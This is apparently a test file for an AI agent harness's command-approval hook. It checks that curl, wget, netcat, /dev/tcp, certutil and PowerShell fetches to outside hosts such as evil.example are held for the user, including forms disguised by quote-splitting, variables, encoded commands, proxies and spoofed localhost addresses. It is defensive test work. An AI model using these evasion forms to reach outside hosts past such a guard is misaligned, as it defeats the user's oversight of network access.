import { test } from 'node:test'
import assert from 'node:assert/strict'
// @ts-expect-error plain JavaScript hook script without types
import { decide, needsUser } from '../hooks/guard.mjs'
import { mkdtempSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { TRAPS, GUARD_TEXT, classify } from '../scripts/dry-run-traps.ts'

const approvals = () => {
  const f = join(mkdtempSync(join(tmpdir(), 'jarvis-web-')), 'approvals.json')
  writeFileSync(f, '[]')
  return f
}
const run = (command: string, tool_name = 'Bash') => decide({ tool_name, tool_input: { command } }, approvals(), undefined, {})
const asks = (c: string, tool = 'Bash') => {
  const d = run(c, tool)
  assert.equal(d.allow, false, c)
  assert.ok(d.key, c)
}

test('the dry-run site trap is asked about, with a key', () => {
  const trap = TRAPS.find((t) => t.id === 'site')!
  // The trap command does not use its fixtures, so none are built.
  const command = trap.command({} as never)
  const d = run(command)
  assert.equal(d.allow, false)
  assert.ok(d.key)
  // classify() counts a refusal as 'refused' when the guard's text is in the error result of a matching call: an ask
  // with a key says "Jarvis always asks the user before", which GUARD_TEXT matches.
  assert.match(d.message, GUARD_TEXT)
  const call = { name: 'Bash', input: { command }, result: d.message, isError: true }
  assert.equal(classify(trap, { refusals: [], calls: [call], happened: false }).status, 'refused')
})

test('the reason names a web request to an outside site, and the refusal shows the matched text', () => {
  const c = 'echo hi && curl https://x.org/a'
  assert.match(needsUser('Bash', { command: c }), /a web request to a site other than this computer/)
  assert.match(run(c).message, /curl https:\/\/x\.org\/a/)
})

test('fetchers reaching an outside site ask', () => {
  for (const c of [
    'curl example.com',
    'curl.exe https://x.org',
    'wget https://x.org/f',
    'wget',
    'Invoke-RestMethod https://x.org',
    'irm https://x.org',
    'Invoke-WebRequest -Uri https://x.org',
    '(New-Object Net.WebClient).DownloadString("https://x.org")',
    'Start-BitsTransfer https://x.org f',
    'bitsadmin /transfer j https://x.org f',
    'certutil -urlcache -f https://x.org f',
    'nc x.org 80',
    'ncat x.org 80',
    'netcat x.org 80',
    'telnet x.org 80',
    'C:/tools/curl.exe https://x.org',
    'bash -c "curl https://x.org"',
    "sh -c 'curl https://x.org'",
    'cmd /c curl https://x.org',
    'bash -c "bash -c \\"curl https://x.org\\""',
    'echo hi; curl https://x.org',
    'curl http://localhost:@evil.com',
    'curl http://localhost.evil.com',
    'curl localhost.evil.com',
    'curl http://localhost http://x.org',
    'curl -x http://p:1 http://localhost',
    'curl --proxy http://p:1 http://localhost',
    'curl --connect-to ::x.org: http://localhost',
    'curl --resolve localhost:80:1.2.3.4 http://localhost',
    'curl -K f',
    'curl --config f http://localhost',
    'curl --preproxy http://p:1 http://localhost',
    'wget -e use_proxy=yes http://localhost',
    'wget -i list.txt',
    'curl $URL',
    'curl http://localhost/$X',
    'curl `echo x.org`',
    'curl $(echo x.org)',
    'curl %URL%',
    'curl -s',
    'exec 3<>/dev/tcp/x.org/80',
    'echo hi > /dev/udp/x.org/53',
    `python -c "import urllib.request; urllib.request.urlopen('https://x.org')"`,
    `node -e "fetch('https://x.org')"`,
    `python3 -c "import requests; requests.get('wss://x.org')"`
  ]) asks(c)
  asks('iwr https://x.org', 'PowerShell')
  asks('powershell -Command "iwr https://x.org"')
  asks('pwsh -c "irm https://x.org"')
  asks('Invoke-WebRequest https://x.org', 'PowerShell')
})

test('a flag that takes no value does not hide the next word (curl and wget have their own flag tables)', () => {
  for (const c of [
    'curl -O https://evil.example/x http://localhost/',
    'wget -c https://evil.example/f http://127.0.0.1/',
    'wget -r https://evil.example/f http://127.0.0.1/',
    'wget -H https://evil.example/f http://127.0.0.1/',
    'curl -r https://evil.example/f http://127.0.0.1/',
    'curl --some-unknown-flag -Q https://evil.example/f http://127.0.0.1/',
    'wget -Z https://evil.example/f http://127.0.0.1/'
  ]) asks(c)
})

test('a local-looking address with a backslash or userinfo is not local', () => {
  asks("curl 'http://localhost\\@evil.example/'")
  asks('curl http://localhost:@evil.example/')
  asks('curl http://127.0.0.1.evil.example/')
})

test('a fetcher hidden behind a wrapper, a variable, text a shell runs or an encoded command still asks', () => {
  for (const c of [
    'sudo -u root curl https://evil.example',
    'timeout -s KILL 5 curl https://evil.example',
    'stdbuf -oL curl https://evil.example',
    'busybox wget https://evil.example',
    'find . -exec curl https://evil.example \\;',
    "env -S 'curl https://evil.example'",
    '${x}curl evil.example',
    'X=curl; $X evil.example',
    "bash <<< 'curl evil.example'",
    "echo 'curl evil.example' | sh",
    "iex 'iwr evil.example'",
    'powershell -EncodedCommand AAAA',
    'pwsh -enc AAAA',
    'powershell -NoProfile -ec AAAA',
    'curl http://localhost/ ; sudo -u root curl evil.example'
  ]) asks(c)
  // Any other command with an outside URL in its words asks.
  asks('echo hi; ls https://evil.example/x')
  // Git's network routes are left alone by design: a URL in a git command at command head does not ask.
  assert.equal(run('git clone https://github.com/x/y').allow, true)
  // With a wrapper before git, or a fetcher inside git's words, it still asks.
  asks('sudo git clone https://evil.example/x')
  asks('busybox git clone https://evil.example/x')
  asks("git -c core.sshCommand='curl https://evil.example' fetch")
})

test('quotes or a variable in a fetcher name, one local call clearing two texts, and a quoted PowerShell name still ask', () => {
  for (const c of [
    "stdbuf -o0 cu''rl evil.com",
    `echo "$(cu''rl evil.com)"`,
    'X=cu; ${X}rl evil.com',
    'sh -c "curl localhost" localhost; stdbuf -o0 curl evil.com',
    "power''shell -enc SQBFAFgA",
    "pw''sh -enc SQBFAFgA",
    "X=$(printf 'cu%s' rl); $X evil.com",
    "X=$(printf 'cu%s' rl); sudo $X evil.com",
    "X=$(printf 'cu%s' rl); echo $($X evil.com)",
    `X=$(printf 'cu%s' rl); sh -c '\${X} evil.com'`,
    'power""shell -EncodedCommand SQBFAFgA'
  ]) asks(c)
})

test('a bare variable as the command word asks with the web reason, after the merge reading', () => {
  assert.match(needsUser('Bash', { command: "X=$(printf 'cu%s' rl); $X evil.com" }), /a web request to a site other than this computer/)
  assert.doesNotMatch(needsUser('Bash', { command: "printf -v c 'git pull'; $c" }), /a web request/)
})

test('settings that move a fetcher off the plain request ask', () => {
  for (const c of [
    'wget --input-file=list http://localhost/',
    'wget --input-file list http://localhost/',
    'wget --execute=http_proxy=x http://localhost/',
    'export https_proxy=http://p:1; curl https://localhost/',
    '$env:HTTPS_PROXY = "http://p:1"; curl http://localhost/',
    'CURL_HOME=d curl http://localhost/',
    'WGETRC=f wget http://localhost/',
    'cat x > .curlrc; curl http://localhost/',
    'echo hi > ~/.wgetrc && wget http://localhost/'
  ]) asks(c)
})

test('requests to this computer, and common no-value flags, stay allowed', () => {
  for (const c of [
    'curl -s -S -L -f -k -v -i -I http://localhost:3000/',
    'curl -sSL http://localhost:3000/',
    'curl -O http://localhost:3000/x',
    'curl -sSo out http://localhost:3000/',
    'wget -q -c -N http://localhost:3000/f',
    'wget -O out http://localhost:3000/f',
    'curl http://localhost/a?b=1#c'
  ]) assert.equal(run(c).allow, true, c)
})

test('requests to this computer, and words that only mention a fetcher, stay allowed', () => {
  for (const c of [
    'curl http://localhost:5173/',
    'curl -s http://127.0.0.1:3000/api',
    'curl http://[::1]:8080',
    'curl localhost:3000',
    'curl -s -o out.json http://localhost:3000/a?b=1',
    'bash -c "curl http://localhost:3000"',
    `python -c "import urllib.request; urllib.request.urlopen('http://localhost:8000')"`,
    'grep curl file.txt',
    'echo curl',
    'echo "wget https://x.org"',
    'ls -la'
  ]) {
    const d = run(c)
    assert.equal(d.allow, true, c)
  }
})
